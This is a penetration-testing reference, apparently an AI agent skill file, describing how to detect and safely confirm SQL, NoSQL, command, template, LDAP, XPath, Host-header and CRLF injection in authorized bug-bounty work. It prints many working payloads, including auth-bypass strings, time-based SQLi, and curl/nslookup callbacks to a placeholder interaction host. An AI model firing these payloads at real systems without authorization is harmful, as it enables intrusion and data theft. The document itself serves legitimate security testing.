# Injection

Injection flaws happen whenever untrusted input is concatenated into an interpreter — SQL, NoSQL,
the OS shell, a template engine, an LDAP/XPath query, an HTTP header — instead of being passed as
data through a parameterised interface. The 2021 OWASP Top 10 folds classic injection and
cross-site scripting into a single category, **A03:2021 – Injection**, and it remains one of the
highest-impact classes in bug bounty: a single confirmed SQL injection or server-side template
injection can mean full database read or remote code execution. This reference is a **methodology**
for finding, *safely confirming*, and reporting injection against a target you are **authorized**
to test.

> **Authorization first.** Everything here assumes the target URL is in an active bug-bounty / VDP
> scope, in a signed pentest engagement, or is an asset you own. Injection testing sends payloads
> that a WAF, a logging pipeline, and the application owner will notice. Read
> `references/01-authorization-and-scope.md` before your first payload. If an endpoint is not clearly
> in scope, treat it as out of scope until proven otherwise.

---

## Scope, rules of engagement, and safety

Injection is the class where a careless payload does real damage. A `'; DROP TABLE`, a `; rm -rf`,
a `{{7*7}}` that turns into `os.system(...)`, or a Collaborator payload fired at a shared host can
destroy data, take down the service, or hit a third party. Discipline is not optional.

- **Confirm, do not exploit.** Your job is to *prove* the interpreter parses your input — a boolean
  that flips, a time delay, an out-of-band DNS hit, an arithmetic result reflected. You almost never
  need to read the whole database, run a real command, or write to disk to demonstrate impact.
- **Non-destructive payloads only.** Never send a payload whose *primary* effect is destructive.
  Prefer read-only / side-effect-free confirmation forms. For any technique with a destructive
  variant (stacked `DROP`/`DELETE`/`UPDATE`, `rm`, `shutdown`, template payloads that spawn a
  reverse shell), stop at the confirmation form documented below and describe the escalation in the
  report rather than performing it.
- **Minimal proof.** A single value (`version()`, `@@version`, a `1+1=2` boolean, one Collaborator
  interaction, `id` output truncated to the first line) is proof. Do not exfiltrate real user data,
  do not dump tables, do not retain PII.
- **Out-of-band probes carry a fixed non-PII marker only.** Any DNS/HTTP callback label must be a
  static, meaningless token you chose in advance (e.g. `ci-probe-7a3f`). **Never** interpolate
  `$(whoami)`, `@@version`, a hostname, an env var, or any system/user data into the OOB label — that
  turns a reach-confirmation into data exfiltration, which this methodology forbids. Prove the
  channel exists; do not use it to carry data out.
- **Respect rate limits.** Fuzzing and blind/time-based extraction generate volume. Throttle
  Intruder, keep concurrency low (see `.claude/skills/burp-suite/references/03-repeater-and-intruder.md`
  → *Resource pool, throttling, delay, and concurrency*), and stop the instant you have proof.
  Time-based blind extraction of a whole string is slow and noisy — prove one character or one delay,
  then stop.
- **Out-of-band goes to your own Collaborator.** Blind injection is confirmed with **Burp
  Collaborator** (`.claude/skills/burp-suite/references/04-scanner-and-dast.md` →
  *Out-of-band detection with Burp Collaborator*). Only use your own Collaborator/OAST domain, never
  a third-party interaction server or an arbitrary host you do not control.
- **No DoS.** Heavy time-delays, `WAITFOR` loops, `SLEEP` fan-out, ReDoS, and billion-laughs style
  payloads can take the service down. Use the *shortest* delay that is statistically distinguishable
  (a few seconds), one request at a time.
- **Stay in scope.** Injection can pivot the server into making requests (OOB SQLi, `xp_dirtree`,
  template/EL RCE). Keep every callback aimed at your own Collaborator and never chain into internal
  services, cloud metadata, or out-of-scope hosts. If a sink reaches out of scope, stop and document.
- **Record everything.** Keep the exact request/response pair, the payload, the timestamp, and which
  parameter carried it. A clean audit trail protects you and makes the report writable.

---

## General injection methodology

The same loop applies to every interpreter below. The differences are only in the payloads.

1. **Map the sink.** From attack-surface mapping (`references/03-attack-surface-mapping.md`),
   enumerate every place input reaches a backend interpreter: URL query and path params, form fields,
   JSON/XML bodies, headers (`User-Agent`, `Referer`, `X-Forwarded-For`, `Host`), cookies,
   file names/metadata, and any value later rendered, logged-and-queried, or shelled out.
2. **Baseline.** In **Repeater**, capture a known-good response for the parameter. Note status,
   length, timing, and any reflected value. Everything you do is a diff against this baseline.
3. **Probe for interpreter breakage.** Send a single metacharacter or a benign expression and watch
   for a *state change*: a 500, a different error, a changed length, a reflected computation, a time
   delay, or an out-of-band callback. This tells you an interpreter is involved and unsanitised.
4. **Confirm deterministically.** Replace the noisy probe with a *controlled* pair of requests that
   must behave differently only if injection exists (true-vs-false boolean, delay-vs-no-delay,
   callback-vs-none, math-vs-literal). One clean pair is worth a hundred error messages.
5. **Assess impact, minimally.** Retrieve the smallest possible evidence of reach (a version string,
   a boolean, one OOB hit). Note *what would be possible* (data read, RCE) without doing it.
6. **Report.** Endpoint, parameter, injection type, the confirming request/response pair, impact,
   and remediation (parameterised queries / safe APIs / allow-listing / sandboxing).

### Where to test in Burp

| Task | Burp tool | Reference |
|------|-----------|-----------|
| Discover the request, edit one parameter at a time | Proxy → Repeater | `burp-suite/references/02-proxy-and-target.md`, `03-repeater-and-intruder.md` |
| Fuzz a parameter across a payload list, auto-grep results | Intruder (Sniper) + Grep-Match | `burp-suite/references/03-repeater-and-intruder.md` |
| Blind / out-of-band confirmation | Collaborator | `burp-suite/references/04-scanner-and-dast.md`, `08-tools-and-utilities.md` |
| Automated first-pass detection & triage | Scanner (Pro) | `burp-suite/references/04-scanner-and-dast.md` |
| High-speed / stateful fuzzing | Turbo Intruder | `burp-suite/references/03-repeater-and-intruder.md`, `06-extensions.md` |

---

## SQL injection (SQLi)

SQL injection is input breaking out of a SQL query. Detection ranges from obvious in-band error
messages to fully blind, inference-only cases. Work down the ladder: in-band → blind
(boolean/time) → out-of-band.

PortSwigger Web Security Academy: <https://portswigger.net/web-security/sql-injection>
PortSwigger SQLi cheat sheet (per-DBMS syntax): <https://portswigger.net/web-security/sql-injection/cheat-sheet>
OWASP: <https://owasp.org/www-community/attacks/SQL_Injection> and the
SQL Injection Prevention Cheat Sheet
<https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html>

### Detection

Send *single*, minimal probes in Repeater and diff against baseline:

```
'                      -> break the string literal
''                     -> immediately repair it (a 500 on ' but 200 on '' strongly implies SQLi)
"                      -> break a double-quoted context
`                      -> MySQL identifier quote
)                      -> break out of a function/grouping
--  or  #  or  /*      -> comment out the tail of the query
```

A syntax error, a 500, a changed response length, or a stack trace on `'` that disappears on `''`
is a strong signal. In numeric contexts, arithmetic that the DB evaluates is a clean tell:

```
id=2          -> baseline
id=3-1        -> if this returns the SAME record as id=2, the value is evaluated as SQL
```

### Confirmation — non-destructive only

Prefer **boolean** and **arithmetic** confirmation, which are inherently read-only. These never
modify data.

Boolean (the response should differ between the always-true and always-false forms):

```
' OR '1'='1' --      (true condition)
' OR '1'='2' --      (false condition)
```

```
' AND '1'='1        (baseline-equivalent)
' AND '1'='2        (should differ if injectable)
```

UNION-based read, kept to metadata only (find the column count first with `ORDER BY n` / a
`NULL,NULL,...` sweep, then pull a version string — never dump user tables):

```
' ORDER BY 1--        increase n until it errors -> column count = n-1
' UNION SELECT NULL-- add NULLs until no error -> confirms column count & UNION works
' UNION SELECT @@version,NULL--   (MSSQL/MySQL)  -> a version string is sufficient proof
' UNION SELECT version(),NULL--   (PostgreSQL)
```

Database-fingerprint one-liners (proof of reach, nothing sensitive):

| DBMS | Version proof | String concat quirk |
|------|---------------|---------------------|
| MySQL / MariaDB | `SELECT @@version` | `'a' 'b'`, `CONCAT()` |
| PostgreSQL | `SELECT version()` | `||` |
| Microsoft SQL Server | `SELECT @@version` | `+` |
| Oracle | `SELECT banner FROM v$version` | `||`, needs `FROM dual` |
| SQLite | `SELECT sqlite_version()` | `||` |

> **Never** confirm with stacked destructive statements (`'; DROP TABLE users--`,
> `'; UPDATE ...`, `'; DELETE ...`). They are unnecessary for proof and are destructive. If the
> platform supports stacked queries, note that in the report; do not execute a destructive one.

### Blind SQLi — boolean inference

When there is no error or reflected data, but the response changes with a true/false condition
(e.g. a "Welcome back" vs generic page), confirm with a controlled pair:

```
xyz' AND (SELECT 'a' FROM dual WHERE 1=1)='a --   -> true page
xyz' AND (SELECT 'a' FROM dual WHERE 1=2)='a --   -> false page
```

Prove the channel with **one** character of a benign value (e.g. the first char of `@@version`),
then stop — do not script a full extraction of sensitive data.

### Blind SQLi — time-based

When the response is identical for true and false, use a *short* deliberate delay as the oracle.
Use the smallest distinguishable delay and one request at a time (no fan-out — that is DoS):

```
MySQL:      ' AND SLEEP(3)-- 
            ' AND IF(1=1,SLEEP(3),0)--       (conditional)
PostgreSQL: ' AND (SELECT pg_sleep(3))-- 
MSSQL:      '; IF(1=1) WAITFOR DELAY '0:0:3'--    (note: stacked; use short delay only)
Oracle:     ' AND 1=(SELECT COUNT(*) FROM ALL_USERS t1,ALL_USERS t2 WHERE ...)  (heavy — avoid; prefer DBMS_LOCK.SLEEP if permitted)
```

Confirm by contrasting `SLEEP(3)` (delay observed) with `SLEEP(0)` (no delay). One clean pair
proves it. Repeated multi-second sleeps at volume degrade the service — do not.

### Out-of-band SQLi (OAST)

If the query executes but neither reflects data nor times reliably, trigger a DNS/HTTP callback to
**your** Burp Collaborator payload. This is the cleanest blind proof and is non-destructive. Use a
**fixed non-PII marker** as the subdomain label — do **not** prepend `@@version`, a username, or any
extracted value to the callback host; that would exfiltrate data. Proving one DNS hit is enough.

```
MSSQL:      '; exec master..xp_dirtree '\\<COLLAB-ID>.oastify.com\a'--
Oracle:     ' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://<COLLAB-ID>.oastify.com/">%p;]>'),'/l') FROM dual--
PostgreSQL: (via COPY ... FROM PROGRAM / large_object where permitted — feature-dependent)
MySQL:      ' UNION SELECT LOAD_FILE('\\\\<COLLAB-ID>.oastify.com\\a')--   (Windows/UNC, feature-dependent)
```

Generate the payload from **Burp → Collaborator** (`Copy to clipboard`), paste your unique subdomain
in place of `<COLLAB-ID>.oastify.com`, and poll for interactions. A single DNS hit confirms
execution. See `.claude/skills/burp-suite/references/04-scanner-and-dast.md` →
*Out-of-band detection with Burp Collaborator* (and `08-tools-and-utilities.md` for the Collaborator
client).

### Burp workflow for SQLi

- **Repeater**: single-parameter probing, boolean pairs, UNION column counting, timing tests. Use
  *Response diff* to compare true/false pages
  (`.claude/skills/burp-suite/references/03-repeater-and-intruder.md`).
- **Intruder (Sniper)**: sweep a curated payload list against one insertion point; set a
  **Grep-Match** rule (e.g. on `SQL`, `syntax`, the DBMS error signature) or a **Grep-Extract** for
  the reflected value; sort by status/length/response time to surface anomalies. Throttle via the
  resource pool.
- **Scanner (Pro)**: an active audit flags SQLi with high signal; treat every finding as a lead to
  confirm manually in Repeater, and triage false positives
  (`.claude/skills/burp-suite/references/04-scanner-and-dast.md` → *False-positive triage*).
- **Turbo Intruder**: only when you need high-throughput inference and have headroom in the RoE.

### sqlmap handoff (scope caution)

Once you have manually confirmed injectability, `sqlmap` automates fingerprinting and (careful)
extraction. It is powerful and *noisy* — treat it as a scoped, throttled tool, not a scanner to
point at everything.

```bash
# Feed the exact confirmed request (saved from Burp: right-click -> Copy to file, or Save item)
sqlmap -r request.txt -p vulnerable_param \
       --batch \
       --level 2 --risk 1 \          # keep risk low: risk>1 includes OR-based / time-based writes
       --technique=BEUT \            # B,E,U,T only — omit 'S' (stacked) and 'Q' to avoid write/destructive paths
       --dbs                         # enumerate DB *names* only as proof; stop there
```

Scope discipline for sqlmap:

- **Never** run `--os-shell`, `--os-pwn`, `--file-write`, `--sql-shell` with destructive statements,
  `--eval` with side effects, or `--dump`/`--dump-all` against a live third-party target.
  `--dbs` / `--current-db` / `--current-user` / `--banner` are sufficient proof of impact.
- Keep `--risk 1` and avoid stacked-query techniques (exclude `S` from `--technique`) so it never
  issues destructive SQL on its own.
- Add `--delay` / `--time-sec` conservatively and `--threads 1` to respect rate limits; do not use
  `-o`/optimization flags that fan out requests.
- Only run it against the **single confirmed parameter** in scope; `--crawl`/`--forms`/`--batch` with
  broad targets can wander out of scope and generate volume.
- Route through Burp for logging/scope enforcement: `--proxy=http://127.0.0.1:8080`.
- Point `--dns-domain`/OAST features only at a domain you control, and only to confirm the channel.

---

## NoSQL injection

NoSQL databases (MongoDB, CouchDB, etc.) are injectable too, usually via **operator injection**
(smuggling query operators like `$ne`, `$gt`, `$regex`) or **syntax/JavaScript injection** (e.g.
`$where`, `mapReduce`). Common in JSON APIs and login forms — a high-value class for a
login/registration/account app.

PortSwigger: <https://portswigger.net/web-security/nosql-injection>
OWASP Testing Guide: Testing for NoSQL Injection
<https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection>

### Detection & confirmation

Operator injection in JSON — turn a string comparison into a truthy operator (safe, read-only,
against **your own** test account):

```json
// baseline login
{"username":"userA","password":"correct-horse"}

// operator injection: "not equal to an impossible value" => always true
{"username":"userA","password":{"$ne":"x"}}

// authentication bypass probe (use only your own account context)
{"username":{"$ne":null},"password":{"$ne":null}}
```

If the second form authenticates or returns data where the string form did not, operator injection
is confirmed. Regex-based confirmation (still read-only):

```json
{"username":"userA","password":{"$regex":"^.*$"}}
```

Query-string / form-encoded equivalent (frameworks that parse `param[$op]` into nested objects):

```
username=userA&password[$ne]=x
```

Syntax-break probes (watch for a 500 / behaviour change):

```
'         "         \        ;        {        }
`'"\`     `; return true; var x='`     (JS-context $where breakage)
```

Boolean confirmation via `$where` / server-side JS (read-only oracle; keep expressions trivial —
**no** loops, sleeps, or heavy computation, which would be DoS):

```json
{"username":"userA","$where":"1==1"}   // true form
{"username":"userA","$where":"1==2"}   // false form
```

### Burp workflow for NoSQL

- **Repeater**: flip a string value to `{"$ne":"x"}` / `{"$regex":"^a"}` and diff the response.
- **Content-type awareness**: for a form-encoded endpoint, try `param[$ne]=x`; for JSON, edit the
  JSON body directly. Repeater's *Content-type conversion* helps switch representations
  (`.claude/skills/burp-suite/references/03-repeater-and-intruder.md`).
- **Intruder**: fuzz an operator list (`$ne`, `$gt`, `$lt`, `$regex`, `$where`, `$exists`) into one
  position; grep for auth-success / data markers.
- **Auth-bypass tie-in**: NoSQL operator injection is a common login-bypass on account apps — pair
  with `.claude/skills/burp-suite/references/05-auth-and-session-testing.md` and
  `references/05-authentication-session-jwt.md`.

---

## ORM / query-builder injection

ORMs (Sequelize, TypeORM, Prisma, Hibernate/JPA, Django ORM, ActiveRecord, GORM) are safe **only
when used with parameterised methods**. Injection re-appears when developers drop to raw SQL, build
`WHERE` clauses by string concatenation, or let user-controlled keys reach operator maps.

Look for:

- **Raw / literal escape hatches**: Sequelize `sequelize.query(...)`,
  `sequelize.literal(userInput)`; Django `.extra()`, `.raw()`, `RawSQL()`, `.annotate()` with raw
  fragments; Hibernate/JPA string-built HQL/JPQL; ActiveRecord `where("col = #{...}")` string
  interpolation; GORM `db.Raw(...)`, `.Where(fmt.Sprintf(...))`; Prisma `$queryRawUnsafe(...)`.
- **Operator/where-object injection** (ORM equivalent of NoSQL operator injection): passing a raw
  JSON filter straight into the query builder so an attacker supplies `{"$gt": ""}` /
  `{"id": {"gt": 0}}`.
- **Mass assignment adjacent**: user-controlled column names in `ORDER BY` / `SELECT` lists that the
  ORM does not parameterise (order-by is a classic non-parameterisable sink).
- **Second-order**: input stored via the ORM, then later concatenated into a raw query.

Confirm the same way as SQL/NoSQL (boolean pair, arithmetic, or operator flip) against the specific
parameter. `ORDER BY` injection confirmation (non-destructive):

```
sort=id           -> baseline order
sort=(CASE WHEN 1=1 THEN name ELSE id END)   -> if ordering changes, the clause is injectable
```

Remediation to cite: parameter binding / prepared statements, allow-listing column names for
sort/filter, and avoiding raw-SQL escape hatches with untrusted input. Where source is in scope,
corroborate with `sast-configuration` / `security-sast` (grep for the raw-query sinks above).

---

## OS command injection

Command injection is input reaching a shell (`system()`, `exec()`, `popen()`, backticks,
`Runtime.exec`, `child_process.exec`, `os.system`, `subprocess` with `shell=True`). It often hides
behind functionality that shells out: PDF/thumbnail generation, ping/traceroute/DNS tools, file
conversion, archive handling, git operations.

PortSwigger: <https://portswigger.net/web-security/os-command-injection>
OWASP: <https://owasp.org/www-community/attacks/Command_Injection> and the OS Command Injection
Defense Cheat Sheet
<https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>

### Detection & confirmation — non-destructive only

Use **separator** and **substitution** metacharacters with a *harmless* command
(`whoami`/`id`/`echo`), never a destructive one:

```
; id
| id
& id
&& whoami
|| whoami
`id`
$(id)
%0a id          (newline)
```

Inline confirmation with a benign, unique marker so you can distinguish injection from reflection:

```
127.0.0.1; echo INJ-$(id | head -c 8)-CONFIRMED
```

> **Never** use destructive or service-affecting commands (`rm`, `mkfs`, `shutdown`, `reboot`,
> `kill`, fork bombs, `:(){ :|:& };:`), and never spawn a reverse shell as "proof". The presence of
> `uid=...` in the response, or a Collaborator hit, *is* the proof.

### Blind command injection (OAST)

If output is not returned, confirm out-of-band. Prefer a **DNS** callback (works even when outbound
HTTP is filtered) to **your** Collaborator payload — this is non-destructive and unambiguous. The
callback label must be a **fixed non-PII marker** you chose in advance; **do not** interpolate
`$(whoami)`, the hostname, or any system/user value into the domain, which would exfiltrate data.

```
& nslookup ci-probe-7a3f.<COLLAB-ID>.oastify.com &
; curl http://<COLLAB-ID>.oastify.com/ci-probe-7a3f ;
`ping -c 1 ci-probe-7a3f.<COLLAB-ID>.oastify.com`
$(nslookup ci-probe-7a3f.<COLLAB-ID>.oastify.com)     # fixed marker only — a single DNS hit proves execution
```

A time-based fallback (short delay only, one request — no loops):

```
& ping -c 3 127.0.0.1 &        (Linux: ~3s)
& ping -n 3 127.0.0.1 &        (Windows)
; sleep 3 ;
```

Contrast `sleep 3` (delay) with `sleep 0` (no delay) for a clean oracle. Keep delays short and
serial to avoid DoS.

### Burp workflow for command injection

- **Repeater**: inject one separator at a time; use a unique echo marker; observe reflected output.
- **Collaborator**: paste your unique payload into DNS/HTTP callback forms; poll for interactions
  (`.claude/skills/burp-suite/references/04-scanner-and-dast.md`,
  `08-tools-and-utilities.md`).
- **Intruder**: fuzz a separator+command list into the parameter; grep for the marker or the
  `uid=`/`Directory of` signature.
- **Scanner (Pro)**: OS command injection (including blind, via Collaborator) is a built-in active
  check — confirm findings manually.

---

## Server-side template injection (SSTI)

SSTI occurs when user input is embedded into a template that is then rendered server-side, letting
you inject template syntax. Impact ranges from data disclosure to full RCE depending on the engine
and its sandbox.

PortSwigger: <https://portswigger.net/web-security/server-side-template-injection>
Methodology and the classic decision tree:
<https://portswigger.net/research/server-side-template-injection>

### Step 1 — Detect

Probe with a polyglot that breaks *both* plaintext and expression contexts, then with
mathematical expressions that only a template engine evaluates:

```
${7*7}      {{7*7}}      <%= 7*7 %>      #{7*7}      ${{7*7}}      *{7*7}
```

Polyglot for a first pass:

```
${{<%[%'"}}%\.
```

If any form renders `49` (or throws a template-specific error), a template engine is evaluating
input. Reflected `49` = evaluation; a raw `{{7*7}}` echoed back = probably just XSS/reflection, not
SSTI (test it as XSS instead — see `references/07-xss-and-client-side.md`).

### Step 2 — Identify the engine

Use engine-specific probes to disambiguate (this drives everything after):

| Probe | Renders / errors like | Likely engine |
|-------|-----------------------|---------------|
| `{{7*7}}` -> `49` and `{{7*'7'}}` -> `7777777` | string repetition | Jinja2 (Python) / Twig (PHP) |
| `{{7*7}}` -> `49` and `{{7*'7'}}` -> error | | Twig behaves differently by version |
| `${7*7}` -> `49` | | FreeMarker / Java EL / Thymeleaf `${...}` |
| `#{7*7}` -> `49` | | Ruby (Slim/ERB-ish), Thymeleaf `#{...}` |
| `<%= 7*7 %>` -> `49` | | ERB (Ruby) / EJS (Node) |
| `{{7*7}}` -> `49`, `{{7*'7'}}` -> `49` | numeric only | Handlebars/others (often logic-less, limited) |
| `@(7*7)` -> `49` | | Razor (.NET) |

Follow PortSwigger's decision tree to converge quickly.

### Step 3 — Escalate *carefully*

Once the engine is known, confirm reach with the **least powerful** payload that proves control —
read a harmless attribute or config value first, not RCE:

```
Jinja2 (safe recon):   {{ config.items() }}         # framework config (may include secrets — redact)
Jinja2 (class walk):   {{ ''.__class__ }}            # proves object access without running commands
Twig:                  {{ _self }} / {{ dump(app) }} (dev only)
FreeMarker (info):     ${.version}                    # version string, no exec
```

> **Escalation discipline.** SSTI frequently *leads* to RCE (e.g. Jinja2
> `{{ ''.__class__.__mro__[1].__subclasses__() ... }}` → `os.popen`). Do **not** run system
> commands, spawn shells, or read arbitrary files beyond the minimum. Prove object/class access or
> print a version string, state in the report that RCE is reachable, and stop. If a command must be
> shown to satisfy the program, use a single harmless one (`id`) and truncate the output — the same
> non-destructive rules as command injection apply.

### Burp workflow for SSTI

- **Repeater**: send `{{7*7}}` / `${7*7}` variants; watch for `49`; then run engine-ID probes.
- **Intruder**: fuzz the polyglot + per-engine probe list into every reflected parameter; grep for
  `49` and template error strings.
- **Extensions**: consider template-injection helper BApps from the BApp Store
  (`.claude/skills/burp-suite/references/06-extensions.md`); `tplmap` exists but is aggressive and
  often auto-escalates to RCE — avoid it against live third-party scope, or run with a benign,
  read-only objective only.

---

## LDAP injection

Untrusted input reaching an LDAP filter (common in enterprise login/search). Breaking filter syntax
lets you alter the boolean logic — classically to bypass authentication or widen a search.

PortSwigger: <https://portswigger.net/web-security/ldap-injection>
OWASP: <https://owasp.org/www-community/attacks/LDAP_Injection> and the LDAP Injection Prevention
Cheat Sheet
<https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html>

Detection — inject filter metacharacters and watch for errors or changed result sets:

```
*        (        )        |        &        \        NUL
```

Confirmation (non-destructive, against your own account/search where possible):

```
# wildcard turns an exact match into "any" -> more/all results returned
search=*

# authentication-bypass probe in a username field (filter break + always-true)
username=*)(uid=*))(|(uid=*
username=admin)(&))          # close the filter early

# always-true injection
*)(objectClass=*)
```

A response that returns *more* entries than a legitimate query, or logs you in with a crafted
username, confirms it. Keep it read-only — LDAP *modify* operations are out of scope for
confirmation.

Burp: fuzz the metacharacter/payload list with Intruder into the login/search parameter; compare
result counts and lengths. Tie login-bypass findings back to
`references/05-authentication-session-jwt.md`.

---

## XPath / XQuery injection

Input reaching an XPath query over an XML datastore. Same boolean/blind logic as SQLi, applied to
XPath.

PortSwigger: <https://portswigger.net/web-security/xpath-injection>
OWASP: <https://owasp.org/www-community/attacks/XPATH_Injection>

Detection — break the XPath string and comment/neutralise:

```
'        "        or 1=1        ' or '1'='1
```

Confirmation (boolean pair, read-only):

```
username=userA' and '1'='1     -> true
username=userA' and '1'='2     -> false

# authentication bypass probe
username=' or '1'='1        password=' or '1'='1
```

Blind XPath uses the same true/false inference as blind SQLi (`string-length()`, `substring()` to
step one character) — prove the channel with a single character, do not extract the whole document.

Burp: Repeater for the boolean pair; Intruder to sweep payloads and, if inferring, to step one
position at a time.

---

## Host header injection

The `Host` header (and `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, absolute request URI,
double `Host`) is user-controllable and often trusted for building absolute URLs, cache keys, and
**password-reset links** — the highest-impact case for a login/registration/account app.

PortSwigger: <https://portswigger.net/web-security/host-header>

Detection & confirmation (all read-only / non-destructive):

```
# reflected/absolute-URL host manipulation -> observe where the host lands
GET / HTTP/1.1
Host: <COLLAB-ID>.oastify.com

# override headers when Host is validated
GET / HTTP/1.1
Host: target.example
X-Forwarded-Host: <COLLAB-ID>.oastify.com

# duplicate Host / absolute URI ambiguity
GET https://target.example/ HTTP/1.1
Host: <COLLAB-ID>.oastify.com
```

**Password-reset poisoning** is the marquee impact: trigger a reset for **your own** test account
with a poisoned `Host`/`X-Forwarded-Host`, and check whether the reset email link points at your
Collaborator domain. That single observation confirms the flaw — **do not** poison another user's
reset and **do not** capture a real user's token. Cross-reference the auth/reset methodology in
`.claude/skills/burp-suite/references/05-auth-and-session-testing.md` and
`references/05-authentication-session-jwt.md`.

Also test for **routing-based SSRF via Host** (`references/08-server-side-vulns.md`) and **web cache
poisoning** where the host reflects into a cached response — but keep cache-poisoning proofs to your
own request/cache-buster so you do not poison the cache for real users.

Burp: Repeater to manipulate the header; Collaborator to catch the callback; Param Miner
(extension) to discover which unkeyed headers the app honours
(`.claude/skills/burp-suite/references/06-extensions.md`).

---

## CRLF injection / HTTP response splitting

Injecting `\r\n` (`%0d%0a`) into a value that is written into an HTTP response header (redirect
`Location`, `Set-Cookie`, custom headers) or a log line. Impact: header injection, cookie setting,
reflected-XSS via injected body, and (in older stacks) response splitting.

PortSwigger (within request smuggling & header topics):
<https://portswigger.net/web-security/request-smuggling>
OWASP: <https://owasp.org/www-community/attacks/HTTP_Response_Splitting>

Detection & confirmation — inject an encoded CRLF plus a benign, unique test header:

```
# add a harmless header to prove the CR/LF is honoured
/redirect?url=%0d%0aX-Injection-Test:%20confirmed

# set a marker cookie (non-destructive proof)
/page?next=%0d%0aSet-Cookie:%20injtest=1

# variants when %0d%0a is filtered
%0a  (LF only)   %E5%98%8A%E5%98%8D  (unicode overlong)   \u000d\u000a
```

Confirm by inspecting the raw response headers in Repeater for your injected `X-Injection-Test:
confirmed` or `Set-Cookie: injtest=1`. **Do not** inject a full second response body to affect other
users or poison shared caches — a single reflected marker header is proof.

Burp: Repeater with "show non-printable characters" on the response; Intruder to fuzz CRLF
encodings; Scanner flags header/CRLF injection actively.

> **Note on request smuggling (HTTP desync).** Related but distinct, and higher-risk: it can affect
> *other users'* requests and shared infrastructure. Only test smuggling with explicit RoE approval,
> use HTTP Request Smuggler's safe detection mode, and never run a proof that captures another
> user's request. See `.claude/skills/burp-suite/references/06-extensions.md`.

---

## Other injection sinks to keep on the checklist

- **Header injection generally** — `User-Agent`, `Referer`, `X-Forwarded-For` reaching SQL/log/OS
  sinks (log injection, second-order SQLi via logs).
- **XML / XXE** — XML parsers resolving external entities (file read / SSRF / OOB). Confirm with an
  OOB entity to your Collaborator carrying a fixed marker; read a harmless file only. Full
  methodology in `references/08-server-side-vulns.md`.
- **SSI (Server-Side Includes)** — `<!--#exec cmd="id"-->` style in `.shtml`; confirm with a benign
  echo/date directive (`<!--#echo var="DATE_LOCAL"-->`), not `cmd=`.
- **Expression Language (EL/OGNL/SpEL)** — Java frameworks (Struts, Spring); `${7*7}`/`%{7*7}`
  evaluation; treat escalation like SSTI (prove eval, don't run destructive commands).
- **GraphQL injection** — query/argument injection into downstream SQL/NoSQL; introspect the schema,
  then test resolver arguments as ordinary injection sinks. See `references/09-api-and-graphql.md`.
- **Second-order / stored injection** — payload stored now, executed later in a different context;
  tag each payload with a unique marker so you can trace where it detonates.

---

## Reporting an injection finding

A strong injection report contains:

- **Location**: exact URL, HTTP method, and the specific parameter/header/field.
- **Type**: injection class and, for SQLi/SSTI, the DBMS/engine identified.
- **Proof**: the *minimal* confirming request/response pair (boolean pair, timing pair, or one
  Collaborator interaction with a fixed marker) — redact any incidental sensitive data.
- **Impact**: what an attacker could achieve (data read, auth bypass, RCE), stated as reachable
  without having exploited it destructively.
- **Remediation**: parameterised queries / prepared statements, safe ORM APIs, input allow-listing,
  output/context encoding, template sandboxing, avoiding shell invocation (use library APIs), and
  validating/normalising the `Host` header. Link the relevant OWASP cheat sheet.
- **Reproduction**: numbered steps a triager can follow in Repeater.

Take the finding through `references/12-triage-verification-reporting.md` (verify, minimise, rate,
report) and tick the injection rows in `references/13-master-checklist.md`.

Cross-references:
`.claude/skills/burp-suite/references/03-repeater-and-intruder.md` (Repeater/Intruder),
`.claude/skills/burp-suite/references/04-scanner-and-dast.md` (Scanner + Collaborator),
`.claude/skills/burp-suite/references/08-tools-and-utilities.md` (Collaborator client),
`references/01-authorization-and-scope.md` (RoE),
`references/03-attack-surface-mapping.md` (finding the sinks),
`references/08-server-side-vulns.md` (XXE / SSRF via Host),
`references/09-api-and-graphql.md` (GraphQL argument injection).
